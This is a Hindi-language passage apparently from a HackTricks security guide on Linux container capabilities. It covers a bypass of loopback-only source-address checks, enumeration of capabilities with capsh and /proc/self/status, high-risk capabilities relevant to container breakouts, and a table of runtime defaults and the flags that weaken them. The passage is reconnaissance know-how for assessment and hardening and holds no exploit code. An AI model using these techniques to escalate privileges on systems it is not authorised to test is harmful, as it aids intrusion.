### <span class="translation-source-anchor" id="local-origin-परतिबंध-और-interface-addresses"></span><span class="translation-source-anchor" id="local-origin-restrictions-and-interface-addresses"></span>स्थानीय स्रोत प्रतिबंध और इंटरफ़ेस पते

कोई लिसनर `127.0.0.1` से आने वाले कनेक्शन अस्वीकार कर सकता है, लेकिन उसी नेटवर्क नेमस्पेस को सौंपे गए किसी अन्य पते को नज़रअंदाज़ कर सकता है। जहाँ उस इंटरफ़ेस से लिसनर तक पहुँचना संभव हो, वहाँ लूपबैक कनेक्शन की तुलना किसी मौजूदा गैर-लूपबैक स्थानीय पते से बाँधे गए कनेक्शन से करें। `CAP_NET_ADMIN` मौजूदा नेमस्पेस में इंटरफ़ेस कॉन्फ़िगर करने की अनुमति दे सकता है, लेकिन उपयुक्त पता पहले से सौंपा गया हो तो इसकी आवश्यकता नहीं है। सामान्य TCP कनेक्शन के लिए `CAP_NET_RAW` पूर्व-आवश्यकता नहीं है। यह स्रोत-पते के वर्गीकरण की विफलता है, कंटेनर से बाहर निकलना नहीं और न ही इस बात का प्रमाण कि एप्लिकेशन किसी विशेषाधिकार-युक्त अनुरोध को मंज़ूरी देगा।<sup>[[1]](#references)[[7]](#references)</sup>

WebSocket लिसनर के लिए, एक मान्य HTTP `101 Switching Protocols` प्रतिक्रिया यह स्थापित करती है कि शुरुआती हैंडशेक पूरा हो गया; इसके बाद आने वाली एप्लिकेशन-स्तर की त्रुटि दिखा सकती है कि कनेक्शन हैंडलर तक पहुँचा। इनमें से कोई भी प्रतिक्रिया यह साबित नहीं करती कि प्रमाणीकरण या अनुरोधित कार्रवाई सफल हुई।<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>जाँच

क्षमता-जाँच का लक्ष्य केवल कच्चे मान निकालना नहीं, बल्कि यह समझना भी है कि क्या प्रक्रिया के पास अपने मौजूदा नेमस्पेस और माउंट स्थिति को जोखिमपूर्ण बनाने के लिए पर्याप्त विशेषाधिकार हैं।

```bash
capsh --print                    # Human-readable capability sets and securebits
grep '^Cap' /proc/self/status    # Raw kernel capability bitmasks
```

यहाँ दिलचस्प बात:

- `capsh --print` `cap_sys_admin`, `cap_sys_ptrace`, `cap_net_admin` या `cap_sys_module` जैसी उच्च-जोखिम वाली क्षमताओं को पहचानने का सबसे आसान तरीका है।
- `CapEff` पंक्ति `/proc/self/status` में बताती है कि अभी वास्तव में कौन-सी क्षमताएँ प्रभावी हैं, न कि केवल यह कि अन्य सेट में क्या उपलब्ध हो सकता है।
- यदि कंटेनर होस्ट के PID, नेटवर्क या उपयोगकर्ता नेमस्पेस भी साझा करता है, या उसमें लिखने योग्य होस्ट माउंट हैं, तो क्षमताओं का डंप बहुत अधिक महत्वपूर्ण हो जाता है।

कच्ची क्षमता-संबंधी जानकारी इकट्ठा करने के बाद, अगला कदम उसका अर्थ समझना है। जाँचें कि क्या प्रक्रिया रूट के रूप में चल रही है, क्या उपयोगकर्ता नेमस्पेस सक्रिय हैं, क्या होस्ट नेमस्पेस साझा किए गए हैं, क्या seccomp लागू है, और क्या AppArmor या SELinux अब भी प्रक्रिया को प्रतिबंधित करते हैं। क्षमताओं का सेट अपने आप में पूरी कहानी नहीं है, लेकिन अक्सर वही बताता है कि एक कंटेनर ब्रेकआउट क्यों सफल होता है और दूसरा, लगभग समान शुरुआती स्थिति के बावजूद, क्यों विफल होता है।

## <span class="translation-source-anchor" id="runtime-defaults"></span>रनटाइम के डिफ़ॉल्ट

| रनटाइम / प्लेटफ़ॉर्म | डिफ़ॉल्ट स्थिति | डिफ़ॉल्ट व्यवहार | कमज़ोर करने के आम मैन्युअल तरीके |
| --- | --- | --- | --- |
| Docker Engine | डिफ़ॉल्ट रूप से कम क्षमताओं वाला सेट | Docker क्षमताओं की एक डिफ़ॉल्ट अनुमति-सूची रखता है और बाकी को हटा देता है | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--cap-add=ALL`, `--privileged` |
| Podman | डिफ़ॉल्ट रूप से कम क्षमताओं वाला सेट | Podman कंटेनर डिफ़ॉल्ट रूप से गैर-विशेषाधिकार-युक्त होते हैं और कम क्षमताओं वाला मॉडल इस्तेमाल करते हैं | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--privileged` |
| Kubernetes | बदलाव न किए जाने पर रनटाइम के डिफ़ॉल्ट मान अपनाता है | यदि कोई `securityContext.capabilities` निर्दिष्ट नहीं की जाती हैं, तो कंटेनर को रनटाइम से डिफ़ॉल्ट क्षमता-समूह मिलता है | `securityContext.capabilities.add`, `drop: [\"ALL\"]` सेट करने में विफल, `privileged: true` |
| Kubernetes के अंतर्गत containerd / CRI-O | आमतौर पर रनटाइम का डिफ़ॉल्ट | प्रभावी समूह, रनटाइम और Pod विनिर्देश—दोनों पर निर्भर करता है | Kubernetes वाली पंक्ति के समान; सीधे OCI/CRI कॉन्फ़िगरेशन में भी क्षमताएँ स्पष्ट रूप से जोड़ी जा सकती हैं |

Kubernetes के लिए महत्वपूर्ण बात यह है कि API कोई एक सार्वभौमिक डिफ़ॉल्ट क्षमता-समूह परिभाषित नहीं करता। यदि Pod क्षमताएँ जोड़ता या हटाता नहीं है, तो वर्कलोड उस नोड के रनटाइम का डिफ़ॉल्ट समूह प्राप्त करता है।

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [capabilities(7) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [2] [Open Container Initiative - Linux कंटेनर कॉन्फ़िगरेशन](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md#process)
- [3] [Docker Docs - Runtime privilege and Linux capabilities](https://docs.docker.com/engine/containers/run/#runtime-privilege-and-linux-capabilities)
- [4] [Kubernetes दस्तावेज़ - किसी कंटेनर के लिए क्षमताएँ सेट करें](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/#set-capabilities-for-a-container)
- [5] [Podman दस्तावेज़ - `--cap-add` और `--cap-drop`](https://docs.podman.io/en/latest/markdown/podman-run.1.html#cap-add-capability)
- [6] [Incus दस्तावेज़ - सुरक्षा](https://linuxcontainers.org/incus/docs/main/explanation/security/)
- [7] [ip(7) - Linux IPv4 प्रोटोकॉल कार्यान्वयन](https://man7.org/linux/man-pages/man7/ip.7.html)
- [8] [RFC 6455 - WebSocket प्रोटोकॉल](https://www.rfc-editor.org/rfc/rfc6455.html)
